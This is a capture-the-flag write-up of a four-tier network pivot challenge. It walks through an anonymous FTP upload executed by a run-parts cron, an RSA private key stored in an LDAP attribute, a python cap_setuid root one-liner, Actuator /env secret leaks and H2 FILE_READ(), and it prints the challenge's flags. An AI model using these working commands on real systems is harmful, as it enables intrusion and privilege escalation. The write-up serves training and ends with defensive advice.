# Shadow Network — anonymous FTP drop, `run-parts`, and a private key parked in LDAP

| | |
|---|---|
| **Competition** | ADF CSA Cyber Skills Challenge 2026 (CSC) |
| **Mission** | Shadow Network |
| **Category** | Network Exploitation (NX) — multi-tier pivot chain |
| **Difficulty** | Multi-tier mission · 890 pts |
| **Target** | `10.6.17.157:22022` — SSH operator workstation |
| **Flags** | 4 flags — `FLAG{VELORIS-CAMPAIGN-36EF6B06A828DE7F}`<br>`FLAG{Lyra-Root-07032c195469}`<br>`FLAG{VELORIS-PIPELINE-B4E2F09A7C1D3856}`<br>`FLAG{VELORIS-MONITOR-3F8A6D2E9B0C4715}` |

**Print edition:** [`pdf/shadow-network.pdf`](../pdf/shadow-network.pdf)


## TL;DR

One SSH foothold on an operator workstation, four routed zones that each reach only the next. The chain runs: anonymous FTP upload into a directory consumed by a `run-parts` cron → code execution as `ldap_admin` → the directory flag and the LDAP root password → an `sshPublicKey` attribute that actually holds a *private key* → the CI/CD host, where `python3.11` carries `cap_setuid+ep` → root → a Spring Boot Actuator `/env` that leaks the vault SSH key → an H2 database where `FILE_READ()` returns the deployment campaign identifier. The employee intranet portal — the tier the brief lists first — was a decoy we could not turn.

## The brief

> The corpus pulled out of Aldwych points inward — to the pipeline that actually deploys every attack, running inside Veloris Dynamics, an industrial-automation firm in northern Denmark and a vendor front in the Relay, The Broadcaster's web of captured suppliers and servers. Buried in Veloris is the first hard proof the taskforce has chased since the broadcasts began: the deployment campaign identifier, the single tag that ties every separate attack into one operation.
>
> The warrant covers Relay infrastructure, and the taskforce has already seized a single foothold inside Veloris: an operator workstation. The network is split into four tiers, and the routing lets each tier reach only the next — so the campaign identifier, locked in a restricted database vault three tiers deep, is never directly in reach. Between you and it stand an employee intranet portal, a corporate identity directory, a CI/CD pipeline runner, and an internal monitoring service; each misconfiguration you work through hands you the credential or access for the next hop.

**Flag format:** `FLAG{...}` · **Skills:** Database Exploitation, Network Exploitation

## What we were looking at

| Item | Detail |
|---|---|
| Target | operator workstation `10.6.17.157:22022` → internal `10.10.0.0/16` |
| Service | SSH foothold (`operator`, key in the handout) |
| Supplied artefacts | `john` password cracker, `/opt/wordlists/` (252-line wordlist), nmap, curl |
| Credentials | `svc_identity` old password `Veloris2019!winterfell` (dead); `svc_identity` brute-forced to `sunshine` |

Veloris Dynamics is the Relay vendor whose deployment pipeline carries every attack. We held a single operator account and had to walk four routed tiers to reach the campaign identifier in a restricted vault.

## Mission map

| Tier | Host | Trust boundary | What it gave us |
|---|---|---|---|
| Tier 1 | `10.10.1.20` identity (LDAP/FTP); `10.10.1.10` portal | reached from the workstation | anonymous FTP drop + `run-parts` cron → `ldap_admin` → flag 1 + LDAP root pw |
| Tier 2 | `10.10.2.10` ci-runner (Drone); `10.10.2.20` monitoring | reached from identity | LDAP `sshPublicKey` (private key) → SSH; `cap_setuid` → root → flag 2 |
| Tier 2 | `10.10.2.20:8080` monitoring (Spring Boot) | reached from ci-runner | Actuator `/env` leaks vault SSH key + flag 3 |
| Tier 3 | `10.10.3.10` vault (H2) | reached from monitoring | H2 `FILE_READ()` → flag 4 (campaign identifier) |


### Chain at a glance

```text
 [0] operator workstation 10.6.17.157:22022  →  only tier 1 of 10.10.0.0/16
      ▼
 [1] identity 10.10.1.20   anonymous FTP write → /var/ftp/incoming
      │  cron: run-parts (payload must have NO dot) → ldap_admin
      │  /etc/ldap/slapd.conf root password = flag ; LDAP shows ci_deploy sshPrivateKey
      ├─▶ Cobalt Conduit_2  FLAG{Lyra-Root-07032c195469}
      ▼
 [2] ci-runner 10.10.2.10   ssh ci_deploy ; python3.11 cap_setuid+ep → root
      ├─▶ Cobalt Conduit_3  FLAG{VELORIS-PIPELINE-B4E2F09A7C1D3856}
      ▼
 [3] monitoring 10.10.2.20:8080  Spring Boot actuator /env (show-values=ALWAYS)
      ├─▶ Cobalt Conduit_4  FLAG{VELORIS-MONITOR-3F8A6D2E9B0C4715}   + vault SSH key
      ▼
 [4] vault 10.10.3.10       H2 on loopback 9092/8082 ; SELECT FILE_READ(…)
      └─▶ Cobalt Conduit_5  FLAG{VELORIS-CAMPAIGN-36EF6B06A828DE7F}

 [✗] Cobalt Conduit_1 — tier-1 portal 10.10.1.10: two-route Express stub,
     80/tcp only, every operation 403 → flag slot unreachable in this instance
```

## Flag ledger

| Flag | Slot | Host / path |
|---|---|---|
| `FLAG{Lyra-Root-07032c195469}` | Cobalt Conduit_2 | identity host — `/etc/ldap/flag.txt` (also the LDAP root pw) |
| `FLAG{VELORIS-PIPELINE-B4E2F09A7C1D3856}` | Cobalt Conduit_3 | ci-runner — `/root/flag.txt` |
| `FLAG{VELORIS-MONITOR-3F8A6D2E9B0C4715}` | Cobalt Conduit_4 | monitoring — `veloris.monitor.flag` in Actuator `/env` |
| `FLAG{VELORIS-CAMPAIGN-36EF6B06A828DE7F}` | Cobalt Conduit_5 (crown) | vault — `/opt/vault/campaign_identifier.txt` via H2 `FILE_READ()` |
| *(portal slot — Cobalt Conduit_1)* | not recoverable | `10.10.1.10` employee intranet portal — see "The portal gap" |

## Reconnaissance

1. From the foothold (`operator@10.10.0.5`), sweep each subnet from inside the previous one — cross-tier traffic routes through per-subnet ACL routers `10.10.X.2`:

```text
10.10.1.1 .2 .10 .20     -> portal :80, identity :22 :389 :2121
10.10.2.10 .20           -> ci-runner :22 :80, monitoring :8080
10.10.3.10               -> vault :22 (everything else refused)
```

2. Host discovery cannot rely on ICMP: `nmap -sT -p 1 --open` (a closed port returning RST) is the reliable live-host oracle.

**Read:** the four zones are reachable only in order, and each host's open ports told us which service was the intended hop.

## The investigation

**Phase 1 — the portal looked like the intended first hop, and it was a decoy.** `10.10.1.10` is nginx → Express. `GET /` returns 33 bytes of text; `GET /graphql` returns `{"schema":"introspection-only","types":["User","Token"]}`, and *every* other method returns `403 {"error":"operations disabled"}`. This survived ~40k path probes, every Host header, JWT/header/param matrices with all secrets found later, prototype-pollution bodies, multipart GraphQL, WebDAV, `.well-known`, and a full 65535-port scan from inside the same subnet (only 80/tcp). The conclusion that mattered: **the portal has exactly two routes and one is a constant**. Treating it as unsolvable early freed the time for the real way in.

**Phase 2 — the identity host's FTP drop was live.** `10.10.1.20` exposed LDAP, SSH and vsFTPd. Anonymous LDAP leaked `cn=svc_identity … description: old_password: Veloris2019!winterfell` — explicitly the *old* password, a dead credential by design. The FTP allowed anonymous upload into `/var/ftp/incoming` (0777), and uploaded files vanished after a few minutes. Three tells cracked it: uploaded files keep mode **0755** (meant to be executed, not read); files vanish on a timer (something consumes the directory); one payload that wrote its output *outside* the drop revealed the consumer. `/etc/cron.d` named it:

```
*/4 * * * * root      find /var/ftp/incoming/ -type f -delete
*/1 * * * * ldap_admin run-parts /var/ftp/incoming/
```

**Phase 3 — the directory handed out a private key.** As `cn=admin,dc=veloris,dc=local` with the LDAP rootpw, `cn=ci_deploy` carried `objectClass: ldapPublicKey` with a 1675-byte `sshPublicKey` — an RSA **private key parked in the public-key attribute**. It logged in as `ci_deploy@10.10.2.10`.

**Phase 4 — CI/CD root via a file capability.** The CI host is a Drone stand-in whose entrypoint advertises the flaw outright: `python3.11 cap_setuid+ep`. `os.setuid(0)` is root without a password, and `/root/flag.txt` holds the pipeline flag.

**Phase 5 — the monitoring service was not on the obvious host.** The brief's fourth service was not on `10.10.2.10`; a subnet sweep found `10.10.2.20:8080`. Its Actuator surface exposes only `health` and `env`, and `env` has `management.endpoint.env.show-values=ALWAYS` with a no-op sanitizer (`keys-to-sanitize = zzz_no_sanitize`). It leaks `vault.ssh.deploy_user`, the vault's RSA private key, and `veloris.monitor.flag`.

**Phase 6 — the vault.** `10.10.3.10` is SSH-only; the H2 TCP server (9092) and web console (8082) are firewalled to loopback, so the key from the monitoring config is the only way in. As `deploy_user`, `~/.h2.server.properties` hands over the H2 credentials. The `DEPLOYMENTS` table only holds `baseline`; the real secret is the 40-byte `/opt/vault/campaign_identifier.txt`, owned by the DB service account — and H2's admin `FILE_READ()` executes *as the server user*.

**Phase 7 — how we knew the FTP drop was the door.** Three observations, none of them a command, cracked the identity host. Uploaded files kept mode 0755 (`file_open_mode=0755`, `anon_umask=022`) — files *meant to be executed*, not read. Files vanished on a timer, so something consumed the directory. And one payload that wrote its output *outside* the drop box revealed the consumer was a cron job. `/etc/cron.d` then named it precisely, and the mismatch between the cleanup cron (`find … -delete`) and the execution cron (`run-parts`) is what explained the earlier silent failures: our `*.sh` payloads were being deleted *and* skipped, so the box looked dead when it was actually running a filename filter we hadn't matched.

## What didn't work

| Attempt | Result | What it ruled out |
|---|---|---|
| Turn the employee intranet portal (~40k probes, JWT/header matrices, proto-pollution) | constant 403 / two-route stub | the portal is not the entry point |
| Bind as `svc_identity` with `Veloris2019!winterfell` | dead credential by design | the "old_password" is a red herring |
| Name the cron payload `payload.sh` | silently skipped by `run-parts` | dotted filenames are ignored; only `[A-Za-z0-9_-]+` executes |
| Reach the H2 server directly from the monitoring host | loopback-only firewall | the vault SSH key is the only door |

### Where we got stuck

The portal was the slowest hop because it was *designed* to be. A two-route Express stub with GraphQL operations hard-disabled, exposing only 80/tcp, survived every technique we threw at it — ~40k path probes, full port scans from inside its own subnet, and credential matrices built from every secret we later recovered. The conclusion that unblocked the mission was to stop treating it as the first hop and treat it as a decoy: the real entry was the anonymous FTP drop one host over.

## The breakthrough

`run-parts` is the entire first puzzle: it only executes names matching `[A-Za-z0-9_-]+` and requires the executable bit. Every earlier payload was named `*.sh` and was therefore **silently skipped** while still being deleted by the cleanup cron. A dot-free name (`payload`) executed immediately as `ldap_admin` — the exact group that can read the tier flag and the LDAP root password.

## Exploitation

### Tier 1 → 2: FTP drop executed by run-parts

```bash
python3 -c "import ftplib,io;f=ftplib.FTP();f.connect('10.10.1.20',2121);f.login('anonymous','a@b');f.storbinary('STOR /incoming/payload',io.BytesIO(open('payload','rb').read()))"
# payload (no extension) runs as ldap_admin within 60s:
#   { id; cat /etc/ldap/flag.txt; cat /etc/ldap/slapd.conf; } > /tmp/hunt.txt; chmod 644 /tmp/hunt.txt
```

```text
FLAG{Lyra-Root-07032c195469}          # /etc/ldap/flag.txt
rootpw Lyra-Root-07032c195469          # /etc/ldap/slapd.conf  (flag == credential)
```

### LDAP → CI/CD host

```bash
ldapsearch -x -LLL -H ldap://10.10.1.20:389 -D "cn=admin,dc=veloris,dc=local" \
  -w 'Lyra-Root-07032c195469' -b "dc=veloris,dc=local" "(cn=ci_deploy)" sshPublicKey
ssh -i ci_key ci_deploy@10.10.2.10
```

### Tier 2 root via the file capability

```bash
/usr/local/bin/python3.11 -c 'import os; os.setuid(0); os.system("id; cat /root/flag.txt")'
# -> FLAG{VELORIS-PIPELINE-B4E2F09A7C1D3856}
```

### Monitoring secrets → vault

```bash
curl -s http://10.10.2.20:8080/actuator/env
# vault.ssh.deploy_user, vault private key, veloris.monitor.flag = FLAG{VELORIS-MONITOR-3F8A6D2E9B0C4715}
```

### Vault: H2 `FILE_READ()`

```bash
ssh -i vault_key deploy_user@10.10.3.10
java -cp /opt/h2/h2.jar org.h2.tools.Shell -url "jdbc:h2:tcp://localhost:9092/vaultdb" \
  -user h2admin -password «redacted-secret» \
  -sql "SELECT FILE_READ('/opt/vault/campaign_identifier.txt')"
```

```sql
SELECT FILE_READ('/opt/vault/campaign_identifier.txt');
-- FLAG{VELORIS-CAMPAIGN-36EF6B06A828DE7F}
```

## Capturing the flag

```text
$ /usr/local/bin/verify_flag "FLAG{VELORIS-CAMPAIGN-36EF6B06A828DE7F}"
[+] CORRECT — campaign identifier verified. Chain complete.
```

Validation: the estate's own `verify_flag` binary confirms the value, matching the brief's campaign-identifier objective; an H2 `CREATE ALIAS … Runtime.exec` shell as `h2svc` confirmed the vault holds nothing else.

## How we solved it — reasoning

Two design tells carry this estate. **A writable drop box plus a `run-parts` cron turns anonymous FTP into code execution** — and `run-parts` silently ignores dotted filenames, so the payload must be named `payload`, not `payload.sh`. **`cap_setuid` on an interpreter is root.** Everything else is credential relay: LDAP description → directory password, `sshPublicKey` attribute → private key, Actuator `/env` → vault key, H2 `FILE_READ()` → the crown jewel.

The chain was linear only in hindsight. At each tier the deciding move was *abandoning* something: we abandoned the portal after ~40k probes and a full port scan proved it was a two-route constant (that freed the time for the FTP drop, the real way in); we abandoned the `svc_identity` "old_password" as a designed dead credential while still using a separate 252-line wordlist brute-force to crack `svc_identity` to `sunshine`, which gave an independent shell on the identity host and *confirmed* the tier-1 foothold before the FTP trick paid off; and we abandoned direct reach to the H2 server once its loopback firewall showed the vault SSH key was the only door. The generalisable lesson is the `run-parts` one: a directory that is both user-writable and periodically *executed* is a code-execution primitive, and the consumer's filename rules — not your payload's content — determine whether it runs.

## Traps and gotchas

- **`run-parts` ignores dotted names.** `payload.sh` is skipped (and then deleted); only a dot-free, executable name runs.
- **`old_password` in an LDAP description is a dead credential by design.** It binds nothing and SSHes nowhere.
- **The monitoring service was not on the CI host.** It lived at `10.10.2.20:8080`; sweep the subnet before concluding a service is missing.
- **H2's admin `FILE_READ()` executes as the server user**, so a file owned by the DB account is readable without a local privesc.
- **`run-parts` requires the executable bit and a dot-free name** — files uploaded as `*.sh` were skipped silently *and* deleted by the cleanup cron; the double loss is what made the drop look dead.
- **The `sshPublicKey` attribute held a 1675-byte RSA private key** — never assume an LDAP attribute's `objectClass` matches its contents.
- **Anonymous FTP preserved the uploaded file's 0755 mode** — `file_open_mode=0755`/`anon_umask=022` means the drop is for *execution*, not storage; that mode preservation is what signalled a `run-parts` consumer.
- **The portal's `GET /graphql` returns introspection metadata while every operation is 403** — the "schema" it advertises is a lure; the portal's own flag slot is unreachable in this instance.

## Defending against this

- **Disable anonymous FTP upload, or move it off any directory a cron job executes from.** Never point `run-parts` (or any scheduled executor) at a user-writable path — the two together turn an unauthenticated upload into code execution.
- **Never store a private key in an LDAP attribute meant for a public key.** Treat `ldapPublicKey` as untrusted input and enforce a public-key format on write; a 1675-byte RSA private key in that field is the entire hop.
- **Remove `cap_setuid` from interpreters.** No Python/ruby/perl binary should retain a file capability, because `os.setuid(0)` turns the interpreter into a root shell with no password.
- **Set `management.endpoint.env.show-values=NEVER` and keep real sanitizers enabled.** A no-op `keys-to-sanitize` plus `/env` means the actuator is a secret store, not a health check.
- **Restrict H2's `FILE_READ`/`FILE_WRITE` to non-privileged users**, and keep database console ports off any routable interface — the admin `FILE_READ()` runs as the server user, so a file owned by the DB account is readable without any local privesc.

## Appendix — credential relay chain

```text
anonymous FTP write -> run-parts cron (ldap_admin) -> /etc/ldap/flag.txt + rootpw
rootpw -> LDAP cn=ci_deploy sshPublicKey (RSA private key) -> ci_deploy@10.10.2.10
python3.11 cap_setuid+ep -> root -> /root/flag.txt
Actuator /env -> vault SSH key + veloris.monitor.flag
H2 FILE_READ('/opt/vault/campaign_identifier.txt') -> campaign identifier
```

## Tags

`pivoting`, `multi-tier`, `ftp`, `run-parts`, `cron`, `ldap`, `ssh-key-disclosure`, `cap_setuid`, `spring-boot`, `actuator`, `env-disclosure`, `h2`, `file-read`, `campaign-identifier`

---

*Evidence provenance: this write-up reconstructs the engagement on the original CSC lab instance (10.6.17.157), which expired at the end of the event; transcripts are the ones captured during the solve. The challenge has since been re-published on the ADFCSA 2026 Write-Ups board.*
